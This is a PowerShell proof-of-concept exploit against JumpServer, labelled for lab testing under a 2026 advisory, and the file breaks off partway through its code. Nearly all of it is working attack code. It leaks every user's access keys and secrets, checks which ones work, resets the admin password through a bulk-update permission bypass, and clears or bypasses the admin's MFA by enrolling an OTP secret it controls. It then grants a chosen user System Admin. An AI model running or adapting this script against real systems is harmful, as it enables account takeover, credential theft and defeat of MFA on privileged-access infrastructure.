<#
.SYNOPSIS
    JumpServer Role Escalation PoC (Lab Testing)
    Advisory: JS-2026.09.09 / GHSA-6rp5-ff2m-qfrm

.DESCRIPTION
    Uses JumpServer's HTTP Signature authentication (hmac-sha256) with a leaked
    AccessKey, then assigns the target user the built-in "System Admin" role.

    Two paths are attempted:

      A. Direct role assignment
         PATCH /api/v1/users/users/<id>/  { "system_roles": ["...0001"] }
         Works only when the caller holds the RBAC role-binding permission.

      B. Admin takeover fallback (object-permission bypass)
         JumpServer's UserObjectPermission blocks non-superusers from updating a
         superuser on the single-object actions update/partial_update/destroy,
         but does NOT cover the bulk action name "partial_bulk_update".
         A bulk PATCH to /api/v1/users/users/ can therefore reset the admin
         password. The resulting admin session is then used to grant the target
         the System Admin role.

    If the admin account has MFA enabled, the password-only login returns
    {"error":"mfa_required", ...}. Two options are supported:

      -MfaCode <code>      Complete the OTP challenge with a valid TOTP code.
                           The login session cookie is carried from
                           /authentication/auth/ to /authentication/mfa/challenge/.
      -DisableAdminMfa     Also bulk-set mfa_level=0 in the same bypass request,
                           then log in with just the password. Use when no TOTP
                           secret/code is available. If the instance forces MFA
                           globally (SECURITY_MFA_AUTH), mfa_level=0 is ignored;
                           in that case the script resets the admin's MFA
                           devices and enrolls a temporary OTP secret through
                           the pre-auth session, then solves the challenge with
                           a locally generated code.

    The discovery account (-Username) follows the same rule: if it has MFA,
    pass -UserMfaCode. Because the key leak is not scoped to the caller, the
    escalation target's own MFA setting never blocks the attack: use any other
    account that can log in.

    Key discovery:

      Manual mode          Supply -AccessKeyID and -AccessKeySecret.
      Auto mode            Supply -Username and -Password instead. The script
                           logs in, calls the access-key leak endpoint, tests
                           every returned ID/secret against /users/profile/,
                           prints a table of which keys work and what they can
                           do, then automatically selects the best working key.
                           -TestOnly stops after printing the results.

                           The leak endpoint is not scoped to the caller (the
                           _rel=not bypass returns every key with its secret),
                           so -Username can be ANY account that can log in.
                           It does not have to be the escalation target, and an
                           MFA-enabled target does not block discovery: use a
                           different account, or pass -UserMfaCode for the
                           discovery account itself.

    FOR AUTHORIZED LAB / CONTROLLED-ENVIRONMENT TESTING ONLY.

.PARAMETER JumpServerUrl
    Base URL of the JumpServer instance (e.g. http://JUMPSERVER_ADDRESS)

.PARAMETER AccessKeyID
    Manual mode: the leaked Access Key ID. Omit this and -AccessKeySecret to
    enable auto-discovery with -Username/-Password.

.PARAMETER AccessKeySecret
    Manual mode: the leaked Access Key Secret.

.PARAMETER Username
    Auto mode: account used to log in and call the leak endpoint. This does NOT
    have to be the escalation target: the access-key leak is not scoped to the
    caller, so any working account (including a service account) returns the
    full key set.

.PARAMETER Password
    Auto mode: password for -Username.

.PARAMETER UserMfaCode
    Auto mode: current OTP/TOTP code for -Username, if that account has MFA
    enabled. Completes the session challenge before the key leak, exactly like
    -MfaCode does for the admin account. Without it, an MFA-protected account
    cannot be used for discovery (supply a non-MFA account instead).

.PARAMETER UserMfaType
    MFA backend used with -UserMfaCode (default: otp)

.PARAMETER TestOnly
    Fetch/test keys, print which ones work, and exit before escalation.
    Works in both manual and auto mode.

.PARAMETER TargetUsername
    The user to elevate (required unless -TestOnly is used)

.PARAMETER AdminUsername
    Superuser account to take over in path B (default: admin)

.PARAMETER NewAdminPassword
    Password written to AdminUsername by the bulk-update bypass

.PARAMETER OrgID
    X-JMS-ORG header to use (default: DEFAULT organization)

.PARAMETER SkipAdminTakeover
    Only attempt path A; do not reset the admin password

.PARAMETER MfaCode
    Current OTP/TOTP code for AdminUsername. Completes the MFA challenge after
    the password reset instead of failing with mfa_required.

.PARAMETER MfaType
    MFA backend used with -MfaCode (default: otp)

.PARAMETER SkipCertificateCheck
    Accept self-signed or otherwise invalid TLS certificates. Use this when the
    JumpServer URL is HTTPS and uses a self-signed certificate. On Windows
    PowerShell 5.1 this installs a process-wide validation callback; on
    PowerShell 6+ it forwards the built-in -SkipCertificateCheck parameter to
    every web request.

.PARAMETER DisableAdminMfa
    Also write mfa_level=0 through the same bulk bypass, so the password-only
    login succeeds even when MFA is enabled. Use when the TOTP secret/code is
    unavailable. If SECURITY_MFA_AUTH forces MFA regardless of mfa_level, the
    script additionally clears the admin's MFA devices and enrolls a temporary
    OTP secret via the pre-auth OTP enrollment endpoint, then completes the
    challenge with a locally generated TOTP code. Clearing the admin's MFA
    requires a working key owned by a different account, because JumpServer
    refuses to reset a user's own MFA; if only the admin's own key is available,
    pass -MfaCode instead. This changes the admin's MFA setting; re-enable it
    after testing.

.EXAMPLE
    # Manual mode: use a known key ID/secret
    .\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "http://JUMPSERVER_ADDRESS" `
        -AccessKeyID "ID" `
        -AccessKeySecret "SECRET" `
        -TargetUsername "YOUR_LOW_PRIVILEGED_USER"

.EXAMPLE
    # Auto mode: leak all keys, test them, pick the best one, then escalate
    .\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "http://JUMPSERVER_ADDRESS" `
        -Username "YOUR_LOW_PRIVILEGED_USER" `
        -Password "YOUR_PASSWORD" `
        -TargetUsername "YOUR_LOW_PRIVILEGED_USER"

.EXAMPLE
    # Auto mode, only show which IDs/secrets work (no escalation)
    .\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "http://JUMPSERVER_ADDRESS" `
        -Username "YOUR_LOW_PRIVILEGED_USER" `
        -Password "YOUR_PASSWORD" `
        -TestOnly

.EXAMPLE
    # Target has MFA: discover keys with a different, non-MFA account
    .\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "http://JUMPSERVER_ADDRESS" `
        -Username "YOUR_LOW_PRIVILEGED_USER" `
        -Password "YOUR_PASSWORD" `
        -TargetUsername "Target_LOW_Privileged_ACCOUNT"

.EXAMPLE
    # Discovery account itself has MFA: supply its current OTP code
    .\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "http://JUMPSERVER_ADDRESS" `
        -Username "Target_LOW_Privileged_ACCOUNT" `
        -Password "YOUR_PASSWORD" `
        -UserMfaCode "YOUR_MFA" `
        -TargetUsername "Target_LOW_Privileged_ACCOUNT"

.EXAMPLE
    # HTTPS instance with a self-signed certificate
    .\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "https://JUMPSERVER_ADDRESS" `
        -Username "YOUR_LOW_PRIVILEGED_USER" `
        -Password "YOUR_PASSWORD" `
        -TargetUsername "YOUR_LOW_PRIVILEGED_USER" `
        -SkipCertificateCheck

.EXAMPLE
    # Admin MFA enabled, valid TOTP code available
    .\Invoke-JSPrivEsc.ps1 ... -TargetUsername "YOUR_LOW_PRIVILEGED_USER" -MfaCode "YOUR_MFA"

.EXAMPLE
    # Admin MFA enabled, no code available
    .\Invoke-JSPrivEsc.ps1 ... -TargetUsername "YOUR_LOW_PRIVILEGED_USER" -DisableAdminMfa
#>

[CmdletBinding()]
param(
    [Parameter(Mandatory)]
    [string]$JumpServerUrl,

    [string]$AccessKeyID = "",
    [string]$AccessKeySecret = "",

    [string]$Username = "",
    [string]$Password = "",

    [string]$TargetUsername = "",

    [switch]$TestOnly,

    [string]$AdminUsername = "admin",
    [string]$NewAdminPassword = "LabReset_2026!Aa",
    [string]$OrgID = "00000000-0000-0000-0000-000000000002",
    [switch]$SkipAdminTakeover,

    [Alias("OtpCode")]
    [string]$MfaCode = "",

    [string]$MfaType = "otp",

    [Alias("LeakMfaCode", "UsernameMfaCode")]
    [string]$UserMfaCode = "",

    [string]$UserMfaType = "otp",

    [switch]$DisableAdminMfa,

    [Alias("Insecure")]
    [switch]$SkipCertificateCheck
)

# ---------------------------------------------------------------------------
# TLS handling
#
# Self-signed lab instances fail certificate validation by default, so accept
# invalid certificates only when -SkipCertificateCheck is supplied.
#
#   PS 5.1  -> process-wide ServicePointManager callback (no per-request switch)
#   PS 6+   -> native -SkipCertificateCheck parameter on every web request
# ---------------------------------------------------------------------------
$script:SkipCertParam = @{}
if ($SkipCertificateCheck) {
    if ($PSVersionTable.PSVersion.Major -ge 6) {
        $script:SkipCertParam = @{ SkipCertificateCheck = $true }
        Write-Verbose "Certificate validation disabled via -SkipCertificateCheck (PowerShell $($PSVersionTable.PSVersion))."
    }
    else {
        if (-not ("JSPrivEscTrustAllCerts" -as [type])) {
            Add-Type @"
using System.Net;
using System.Net.Security;
using System.Security.Cryptography.X509Certificates;
public class JSPrivEscTrustAllCerts {
    public static void Enable() {
        ServicePointManager.ServerCertificateValidationCallback =
            (sender, cert, chain, errors) => true;
    }
}
"@
        }
        [JSPrivEscTrustAllCerts]::Enable()
        Write-Verbose "Certificate validation disabled via ServicePointManager callback (PowerShell $($PSVersionTable.PSVersion))."
    }
}

if ($PSVersionTable.PSVersion.Major -lt 6) {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
}

# Merge the platform-specific certificate option into a request hashtable.
# Also normalizes options that differ between Windows PowerShell and PS 6+.
function Merge-JSSkipCertParam {
    param([hashtable]$Params)

    # -UseBasicParsing only matters on 5.1; drop it on newer hosts so parameter
    # binding cannot fail if the alias is ever removed.
    if ($PSVersionTable.PSVersion.Major -ge 6) {
        [void]$Params.Remove("UseBasicParsing")
    }

    foreach ($key in $script:SkipCertParam.Keys) {
        $Params[$key] = $script:SkipCertParam[$key]
    }
    return $Params
}

# Give a targeted hint instead of a bare TLS error.
function Write-JSCertHint {
    param([string]$Message)

    if ($Message -match "(?i)SSL|TLS|certificate|trust relationship|authenticity") {
        Write-Warning "TLS/certificate error detected. If the target uses a self-signed certificate, re-run with -SkipCertificateCheck."
    }
}

# Windows PowerShell 5.1 decodes JSON without a charset as Latin-1, so UTF-8
# text (e.g. the Chinese role name 系统管理员) turns into "ç³»ç»ç®¡çå".
# Reverse that only when the string is a pure Latin-1 mojibake candidate.
function ConvertFrom-JSMojibake {
    param([string]$Text)

    if (-not $Text) { return $Text }

    $hasHigh = $false
    foreach ($ch in $Text.ToCharArray()) {
        $code = [int]$ch
        if ($code -gt 0xFF) { return $Text }   # genuine Unicode (PS 6+): keep
        if ($code -ge 0x80) { $hasHigh = $true }
    }
    if (-not $hasHigh) { return $Text }

    $latin1 = [System.Text.Encoding]::GetEncoding(28591)
    $strictUtf8 = New-Object System.Text.UTF8Encoding($false, $true)
    try {
        $fixed = $strictUtf8.GetString($latin1.GetBytes($Text))
        if ($fixed -ne $Text) { return $fixed }
    }
    catch { }
    return $Text
}

# Human-readable role label, with a stable English hint for the built-in role.
function Get-JSRoleDisplayName {
    param($Role)

    $name = ConvertFrom-JSMojibake -Text $Role.display_name
    if ($Role.id -eq $SystemAdminRole -and $name -ne "System Admin") {
        return "$name (System Admin)"
    }
    return $name
}

$baseUrl = $JumpServerUrl.TrimEnd('/')
$SystemAdminRole = "00000000-0000-0000-0000-000000000001"

# ---------------------------------------------------------------------------
# JumpServer HTTP Signature generator
# ---------------------------------------------------------------------------
function Get-JSAuthHeaders {
    param(
        [string]$Method,
        [string]$Uri,
        [string]$KeyID = $AccessKeyID,
        [string]$KeySecret = $AccessKeySecret
    )

    $dateStr = (Get-Date).ToUniversalTime().ToString("r")
    $parsedUri = [System.Uri]$Uri
    $reqTarget = "$($Method.ToLower()) $($parsedUri.PathAndQuery)"
    $signingString = "(request-target): $reqTarget`naccept: application/json`ndate: $dateStr"

    $hmac = New-Object System.Security.Cryptography.HMACSHA256
    $hmac.Key = [System.Text.Encoding]::UTF8.GetBytes($KeySecret)
    $sig = [Convert]::ToBase64String(
        $hmac.ComputeHash([System.Text.Encoding]::UTF8.GetBytes($signingString))
    )

    return @{
        "Accept"        = "application/json"
        "Content-Type"  = "application/json"
        "Date"          = $dateStr
        "Authorization" = "Signature keyId=`"$KeyID`",algorithm=`"hmac-sha256`",headers=`"(request-target) accept date`",signature=`"$sig`""
        "X-JMS-ORG"     = $OrgID
    }
}

function Invoke-JSAPI {
    param(
        [string]$Method,
        [string]$Endpoint,
        [object]$Body = $null,
        [string]$KeyID = $AccessKeyID,
        [string]$KeySecret = $AccessKeySecret
    )

    $uri = "$baseUrl$Endpoint"
    $headers = Get-JSAuthHeaders -Method $Method -Uri $uri -KeyID $KeyID -KeySecret $KeySecret

    $params = @{
        Uri             = $uri
        Method          = $Method
        Headers         = $headers
        UseBasicParsing = $true
    }
    $params = Merge-JSSkipCertParam -Params $params

    if ($null -ne $Body) {
        $params["Body"] = ConvertTo-Json -InputObject $Body -Depth 10
    }

    try {
        return (Invoke-RestMethod @params)
    }
    catch {
        $status = $_.Exception.Response.StatusCode.value__
        Write-Warning "API $Method $Endpoint -> HTTP $status : $($_.ErrorDetails.Message)"
        Write-JSCertHint -Message "$($_.Exception.Message) $($_.ErrorDetails.Message)"
        return $null
    }
}

# ---------------------------------------------------------------------------
# Key discovery (auto mode)
# ---------------------------------------------------------------------------
function Get-JSUserToken {
    param(
        [string]$Username,
        [string]$Password
    )

    $session = New-Object Microsoft.PowerShell.Commands.WebRequestSession
    $loginBody = @{ username = $Username; password = $Password } | ConvertTo-Json

    function Invoke-LeakAccountLogin {
        $loginParams = @{
            Uri             = "$baseUrl/api/v1/authentication/auth/"
            Method          = "POST"
            ContentType     = "application/json"
            Body            = $loginBody
            WebSession      = $session
            UseBasicParsing = $true
        }
        $loginParams = Merge-JSSkipCertParam -Params $loginParams
        return Invoke-RestMethod @loginParams
    }

    try {
        $login = Invoke-LeakAccountLogin
    }
    catch {
        $status = $_.Exception.Response.StatusCode.value__
        Write-JSCertHint -Message $_.Exception.Message
        throw "Leak-account login failed (HTTP $status): $($_.ErrorDetails.Message)"
    }

    if ($login.token) {
        return $login.token
    }

    if ($login.error -ne "mfa_required") {
        throw "Leak-account login returned an unexpected response: $($login | ConvertTo-Json -Compress -Depth 5)"
    }

    $choices = @($login.data.choices)
    Write-Host "  Leak account '$Username' requires MFA (choices: $($choices -join ', '))." -ForegroundColor Yellow

    if (-not $UserMfaCode) {
        throw ("Leak account '$Username' has MFA enabled and no -UserMfaCode was supplied. " +
            "Either pass -UserMfaCode <current $($choices[0])>, or use -Username/-Password with any other account: " +
            "the key leak is not scoped to the caller, so the discovery account does not have to be the escalation target.")
    }

    $challengeBody = @{ type = $UserMfaType; code = $UserMfaCode } | ConvertTo-Json
    try {
        $challengeParams = @{
            Uri             = "$baseUrl/api/v1/authentication/mfa/challenge/"
            Method          = "POST"
            ContentType     = "application/json"
            Body            = $challengeBody
            WebSession      = $session
            UseBasicParsing = $true
        }
        $challengeParams = Merge-JSSkipCertParam -Params $challengeParams
        Invoke-RestMethod @challengeParams | Out-Null
    }
    catch {
        $status = $_.Exception.Response.StatusCode.value__
        Write-JSCertHint -Message $_.Exception.Message
        throw "Leak-account MFA challenge failed (HTTP $status): $($_.ErrorDetails.Message)"
    }
    Write-Host "  Leak-account MFA challenge accepted." -ForegroundColor Green

    # Session now carries auth_mfa=1; repeat the login to get the Bearer token.
    $login = Invoke-LeakAccountLogin
    if (-not $login.token) {
        throw "Leak-account login after MFA did not return a token: $($login | ConvertTo-Json -Compress -Depth 5)"
    }
    return $login.token
}

function Get-JSLeakedKeys {
    param(
        [string]$Token,
        [string]$Username
    )

    $headers = @{
        "Authorization" = "Bearer $Token"
        "Accept"        = "application/json"
    }

    $helper = {
        param([string]$QueryString)

        $leakParams = @{
            Uri             = "$baseUrl/api/v1/authentication/access-keys/?$QueryString"
            Headers         = $headers
            UseBasicParsing = $true
            ErrorAction     = "Stop"
        }
        $leakParams = Merge-JSSkipCertParam -Params $leakParams
        try {
            $resp = Invoke-RestMethod @leakParams
        }
        catch {
            $status = $_.Exception.Response.StatusCode.value__
            Write-JSCertHint -Message $_.Exception.Message
            throw "Access-key leak request failed (HTTP $status): $($_.ErrorDetails.Message)"
        }

        if ($null -eq $resp) { return @() }
        if ($resp -is [System.Array]) { return @($resp) }
        if ($resp.PSObject.Properties.Name -contains "results") { return @($resp.results) }
        return @($resp)
    }

    $encoded = [uri]::EscapeDataString($Username)
    $keys = @(& $helper "user__username=$encoded&_rel=not&action=create")

    # The bypass is not scoped to the caller; if a build honours the username
    # filter instead, retry without it so service-account keys are still seen.
    if ($keys.Count -eq 0) {
        $keys = @(& $helper "_rel=not&action=create")
    }

    return $keys
}

function Invoke-JSKeyProbe {
    param(
        [string]$KeyID,
        [string]$KeySecret,
        [string]$Method,
        [string]$Endpoint,
        [object]$Body = $null
    )

    $uri = "$baseUrl$Endpoint"
    $headers = Get-JSAuthHeaders -Method $Method -Uri $uri -KeyID $KeyID -KeySecret $KeySecret

    $probeParams = @{
        Uri             = $uri
        Method          = $Method
        Headers         = $headers
        UseBasicParsing = $true
        ErrorAction     = "Stop"
    }
    if ($null -ne $Body) {
        $probeParams["Body"] = ConvertTo-Json -InputObject $Body -Depth 10 -Compress
    }
    $probeParams = Merge-JSSkipCertParam -Params $probeParams

    try {
        $resp = Invoke-WebRequest @probeParams
        return @{ Status = [int]$resp.StatusCode; Allowed = $true }
    }
    catch {
        $status = 0
        if ($_.Exception.Response) {
            $status = [int]$_.Exception.Response.StatusCode
        }
        # 400/404 still prove the permission check passed; only 401/403 deny.
        return @{ Status = $status; Allowed = ($status -ne 401 -and $status -ne 403) }
    }
}

function Test-JSKey {
    param(
        [string]$KeyID,
        [string]$KeySecret
    )

    $uri = "$baseUrl/api/v1/users/profile/"
    $headers = Get-JSAuthHeaders -Method "GET" -Uri $uri -KeyID $KeyID -KeySecret $KeySecret

    $result = [pscustomobject]@{
        KeyID            = $KeyID
        KeySecret        = $KeySecret
        Works            = $false
        Status           = 0
        Username         = ""
        IsSuperuser      = $false
        IsServiceAccount = $false
        CanViewUser      = $false
        CanChangeUser    = $false
        CanBindRole      = $false
        PermCount        = 0
        Error            = ""
    }

    try {
        $probeParams = @{
            Uri             = $uri
            Method          = "GET"
            Headers         = $headers
            UseBasicParsing = $true
        }
        $probeParams = Merge-JSSkipCertParam -Params $probeParams
        $resp = Invoke-WebRequest @probeParams
        $profile = $resp.Content | ConvertFrom-Json
        $perms = if ($profile.perms) { @($profile.perms) } else { @() }

        $result.Works = $true
        $result.Status = [int]$resp.StatusCode
        $result.Username = $profile.username
        $result.IsSuperuser = [bool]$profile.is_superuser
        $result.IsServiceAccount = [bool]$profile.is_service_account
        $result.PermCount = $perms.Count
        $result.CanViewUser = $perms -contains "users.view_user"
        $result.CanChangeUser = $perms -contains "users.change_user"
        $result.CanBindRole = $perms -contains "rbac.add_systemrolebinding"
    }
    catch {
        if ($_.Exception.Response) {
            $result.Status = [int]$_.Exception.Response.StatusCode
        }
        $result.Error = $_.ErrorDetails.Message
        Write-JSCertHint -Message $_.Exception.Message
    }

    if ($result.Works) {
        # Service accounts may omit the perms array entirely, so verify the
        # real capability instead of trusting (or missing) the reported list.
        if (-not $result.CanViewUser) {
            $view = Invoke-JSKeyProbe -KeyID $KeyID -KeySecret $KeySecret `
                -Method "GET" -Endpoint "/api/v1/users/users/?limit=1"
            $result.CanViewUser = ($view.Status -eq 200)
        }
        if (-not $result.CanChangeUser) {
            # A bulk PATCH with a non-existent ID exercises the permission check
            # without modifying anything.
            $probeBody = @(@{ id = "00000000-0000-0000-0000-0000000000ff"; password = "ProbeNotAUser1" })
            $change = Invoke-JSKeyProbe -KeyID $KeyID -KeySecret $KeySecret `
                -Method "PATCH" -Endpoint "/api/v1/users/users/" -Body $probeBody
            $result.CanChangeUser = $change.Allowed
        }
    }

    return $result
}

function Show-JSKeyResults {
    param([object[]]$Results)

    Write-Host ""
    Write-Host "  Access key test results:" -ForegroundColor Cyan
    Write-Host ("  {0,-38} {1,-6} {2,-5} {3,-5} {4,-5} {5,-11} {6,-9} {7}" -f `
        "KEY ID", "STATUS", "WORKS", "SUPER", "view", "change_user", "bind_role", "OWNER")

    foreach ($r in $Results) {
        $works = if ($r.Works) { "yes" } else { "no" }
        $super = if ($r.IsSuperuser) { "yes" } else { "no" }
        $view = if ($r.CanViewUser) { "yes" } else { "no" }
        $changeUser = if ($r.CanChangeUser) { "yes" } else { "no" }
        $bindRole = if ($r.CanBindRole) { "yes" } else { "no" }
        $owner = if ($r.Username) { $r.Username } else { "-" }
        Write-Host ("  {0,-38} {1,-6} {2,-5} {3,-5} {4,-5} {5,-11} {6,-9} {7}" -f `
            $r.KeyID, $r.Status, $works, $super, $view, $changeUser, $bindRole, $owner)
    }

    $working = @($Results | Where-Object { $_.Works })
    if ($working.Count -eq 0) {
        Write-Host "  No working access keys found." -ForegroundColor Red
        return
    }

    Write-Host ""
    Write-Host "  Working keys (ID + secret):" -ForegroundColor Green
    foreach ($r in $working) {
        Write-Host ("    {0}  {1}  owner={2}  super={3}  view={4}  change_user={5}  bind_role={6}" -f `
            $r.KeyID, $r.KeySecret, $r.Username, $r.IsSuperuser, $r.CanViewUser, $r.CanChangeUser, $r.CanBindRole)
    }
}

function Select-JSKey {
    param([object[]]$Results)

    $working = @($Results | Where-Object { $_.Works })
    if ($working.Count -eq 0) { return $null }

    $chosen = $working | Where-Object { $_.IsSuperuser } | Select-Object -First 1
    if (-not $chosen) { $chosen = $working | Where-Object { $_.CanBindRole } | Select-Object -First 1 }
    if (-not $chosen) { $chosen = $working | Where-Object { $_.CanChangeUser -and $_.CanViewUser } | Select-Object -First 1 }
    if (-not $chosen) { $chosen = $working | Where-Object { $_.CanChangeUser } | Select-Object -First 1 }
    if (-not $chosen) { $chosen = $working | Where-Object { $_.CanViewUser } | Select-Object -First 1 }
    if (-not $chosen) { $chosen = $working | Select-Object -First 1 }
    return $chosen
}

function Get-JSUser {
    param([string]$Username)

    $encoded = [uri]::EscapeDataString($Username)
    $endpoint = "/api/v1/users/users/?username=$encoded"

    $keys = @($script:KeyCandidates | Where-Object { $_.Works })
    if ($keys.Count -eq 0) {
        $keys = @([pscustomobject]@{ KeyID = $AccessKeyID; KeySecret = $AccessKeySecret })
    }

    foreach ($k in $keys) {
        $resp = Invoke-JSAPI -Method "GET" -Endpoint $endpoint -KeyID $k.KeyID -KeySecret $k.KeySecret
        if (-not $resp) { continue }

        $list = if ($resp.PSObject.Properties.Name -contains "results") { @($resp.results) } else { @($resp) }
        $found = $list | Where-Object { $_.username -eq $Username } | Select-Object -First 1
        if ($found) {
            # Adopt the key that can actually read users for the steps that follow.
            $script:AccessKeyID = $k.KeyID
            $script:AccessKeySecret = $k.KeySecret
            return $found
        }
    }
    return $null
}

function Test-IsSystemAdmin {
    param($User)
    if ($null -eq $User) { return $false }
    if ($User.is_superuser) { return $true }

    # Compare IDs as well: display names are localized (e.g. 系统管理员).
    $roleIds = @($User.system_roles | ForEach-Object { $_.id })
    if ($roleIds -contains $SystemAdminRole) { return $true }
    return @($User.system_roles | ForEach-Object { $_.display_name }) -contains "System Admin"
}

# ---------------------------------------------------------------------------
# Forced-MFA bypass helpers.
#
# SECURITY_MFA_AUTH (global MFA) is evaluated in User.mfa_force_enabled and
# overrides the per-user mfa_level, so bulk-writing mfa_level=0 is not enough.
# The pre-auth session created by a correct password (auth_password + user_id,
# but auth_mfa unset) is, however, allowed to enroll an OTP device through
# /core/auth/profile/otp/enable/bind/. We use that to bind a secret we know,
# generate the TOTP locally, and then satisfy the MFA challenge.
# ---------------------------------------------------------------------------
function ConvertFrom-JSBase32 {
    param([string]$Text)

    $alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
    $clean = ($Text.ToUpperInvariant() -replace '[^A-Z2-7]', '')
    $bits = New-Object System.Text.StringBuilder
    foreach ($ch in $clean.ToCharArray()) {
        $idx = $alphabet.IndexOf($ch)
        if ($idx -lt 0) { throw "Invalid base32 character '$ch'." }
        [void]$bits.Append([Convert]::ToString($idx, 2).PadLeft(5, '0'))
    }

    $bitString = $bits.ToString()
    $bytes = New-Object System.Collections.Generic.List[byte]
    for ($i = 0; $i + 8 -le $bitString.Length; $i += 8) {
        $bytes.Add([Convert]::ToByte($bitString.Substring($i, 8), 2))
    }
    return $bytes.ToArray()
}

function Get-JSTotpCode {
    param(
        [string]$Secret,
        [int]$Digits = 6,
        [int]$Period = 30,
        [DateTimeOffset]$AtTime = [DateTimeOffset]::MinValue
    )

    if ($AtTime -eq [DateTimeOffset]::MinValue) {
        $AtTime = [DateTimeOffset]::UtcNow
    }

    $key = ConvertFrom-JSBase32 -Text $Secret
    $counter = [int64][Math]::Floor($AtTime.ToUnixTimeSeconds() / $Period)
    $counterBytes = [BitConverter]::GetBytes($counter)
    if ([BitConverter]::IsLittleEndian) { [Array]::Reverse($counterBytes) }

    $hmac = New-Object System.Security.Cryptography.HMACSHA1
    try {
        $hmac.Key = $key
        $hash = $hmac.ComputeHash($counterBytes)
    }
    finally {
        $hmac.Dispose()
    }

    $offset = $hash[$hash.Length - 1] -band 0x0F
    $binary = (($hash[$offset] -band 0x7F) * 16777216) +
              (($hash[$offset + 1] -band 0xFF) * 65536) +
              (($hash[$offset + 2] -band 0xFF) * 256) +
              ($hash[$offset + 3] -band 0xFF)
    $otp = [int64]($binary % [Math]::Pow(10, $Digits))
    return $otp.ToString().PadLeft($Digits, '0')
}

function Reset-JSUserMfa {
    param(
        [string]$UserId,
        [string]$Username = ""
    )

    if (-not $UserId) { return $false }

    $keys = @($script:KeyCandidates | Where-Object { $_.Works })
    if ($keys.Count -eq 0) {
        $keys = @([pscustomobject]@{
            KeyID       = $AccessKeyID
            KeySecret   = $AccessKeySecret
            Username    = ""
            CanViewUser = $true
        })
    }

    # JumpServer refuses to reset a user's own MFA ("Could not reset self otp"),
    # so drop keys owned by the target account.
    if ($Username) {
        $keys = @($keys | Where-Object { $_.Username -ne $Username })
    }
    if ($keys.Count -eq 0) {
        Write-Warning ("Every usable access key belongs to '$Username'; JumpServer refuses " +
            "to reset a user's own MFA.")
        return $false
    }

    # The reset endpoint resolves through the user list, so prefer keys with
    # users.view_user.
    $keys = @($keys | Sort-Object -Property @{
        Expression = { if ($_.CanViewUser) { 0 } else { 1 } }
    })

    $endpoint = "/api/v1/users/users/$UserId/mfa/reset/"
    foreach ($k in $keys) {
        $resp = Invoke-JSAPI -Method "GET" -Endpoint $endpoint `
            -KeyID $k.KeyID -KeySecret $k.KeySecret
        if ($resp -and $resp.msg -eq "success") {
            $script:AccessKeyID = $k.KeyID
            $script:AccessKeySecret = $k.KeySecret
            return $true
        }
    }
    return $false
}

function New-JSAdminOtpBypass {
    param(
        [Microsoft.PowerShell.Commands.WebRequestSession]$Session,
        [string]$Username,
        [string]$UserId
    )

    if (-not $UserId) {
        $user = Get-JSUser -Username $Username
        if ($user) { $UserId = $user.id }
    }
    if (-not $UserId) {
        throw "Cannot resolve the admin user ID needed for the forced-MFA bypass."
    }

    if (Reset-JSUserMfa -UserId $UserId -Username $Username) {
        Write-Host "  Cleared the admin's existing MFA devices." -ForegroundColor Yellow
    }
    else {
        Write-Host "  Could not clear existing MFA devices; attempting OTP bind anyway." -ForegroundColor Yellow
    }

    # If the reset was rejected, an existing OTP secret makes the bind page
    # redirect to an "already bound" message. Detect that early.
    $adminState = Get-JSUser -Username $Username
    if ($adminState -and $adminState.is_otp_secret_key_bound) {
        throw ("The admin '$Username' still has an OTP secret bound and it could not be " +
            "reset (JumpServer refuses self-reset, so another user's key is required). " +
            "Supply -MfaCode instead.")
    }

    $bindUri = "$baseUrl/core/auth/profile/otp/enable/bind/"
    $getParams = @{
        Uri             = $bindUri
        Method          = "GET"
        WebSession      = $Session
        UseBasicParsing = $true
        ErrorAction     = "Stop"
    }
    $getParams = Merge-JSSkipCertParam -Params $getParams
    try {
        $page = Invoke-WebRequest @getParams
    }
    catch {
        $status = 0
        if ($_.Exception.Response) { $status = [int]$_.Exception.Response.StatusCode }
        Write-JSCertHint -Message $_.Exception.Message
        throw "Could not open the OTP enrollment page (HTTP $status)."
    }

    $html = [string]$page.Content
    $secretMatch = [regex]::Match($html, 'Secret:\s*([A-Z2-7]+)')
    if (-not $secretMatch.Success) {
        # Fallback: the otpauth:// URI embedded in the QR-code JavaScript.
        $secretMatch = [regex]::Match($html, 'secret=([A-Z2-7]+)')
    }
    if (-not $secretMatch.Success) {
        throw ("Could not enroll a new OTP device for '$Username'. The admin may already " +
            "have an OTP secret that could not be reset, or the pre-auth session was rejected. " +
            "Supply -MfaCode instead.")
    }
    $secret = $secretMatch.Groups[1].Value

    $csrfMatch = [regex]::Match($html, 'name="csrfmiddlewaretoken"\s+value="([^"]+)"')
    if (-not $csrfMatch.Success) {
        throw "Could not obtain a CSRF token from the OTP enrollment page."
    }
    $csrf = $csrfMatch.Groups[1].Value

    # Anchor the server clock when the enrollment page arrives. The caller
    # generates a fresh code from this anchor just before the challenge, so a
    # slow re-login cannot make the code stale.
    $localAtServerTime = [DateTimeOffset]::UtcNow
    $serverTime = $localAtServerTime
    $dateHeader = $page.Headers['Date']
    if ($dateHeader) {
        try {
            $serverTime = [DateTimeOffset]::Parse(
                [string]$dateHeader,
                [System.Globalization.CultureInfo]::InvariantCulture
            )
        }
        catch { }
    }

    # The bind POST itself must carry a valid code.
    $elapsed = ([DateTimeOffset]::UtcNow - $localAtServerTime).TotalSeconds
    $code = Get-JSTotpCode -Secret $secret -AtTime $serverTime.AddSeconds($elapsed)
    Write-Verbose "Temporary OTP secret: $secret (code: $code)"

    $postParams = @{
        Uri                = $bindUri
        Method             = "POST"
        Body               = @{
            csrfmiddlewaretoken = $csrf
            otp_code            = $code
        }
        WebSession         = $Session
        Headers            = @{ Referer = $bindUri }
        ContentType        = "application/x-www-form-urlencoded"
        UseBasicParsing    = $true
        ErrorAction        = "Stop"
        MaximumRedirection = 10
    }
    $postParams = Merge-JSSkipCertParam -Params $postParams
    try {
        $bindResponse = Invoke-WebRequest @postParams
    }
    catch {
        $status = 0
        if ($_.Exception.Response) { $status = [int]$_.Exception.Response.StatusCode }
        Write-JSCertHint -Message $_.Exception.Message
        throw "Could not bind the temporary OTP device (HTTP $status)."
    }

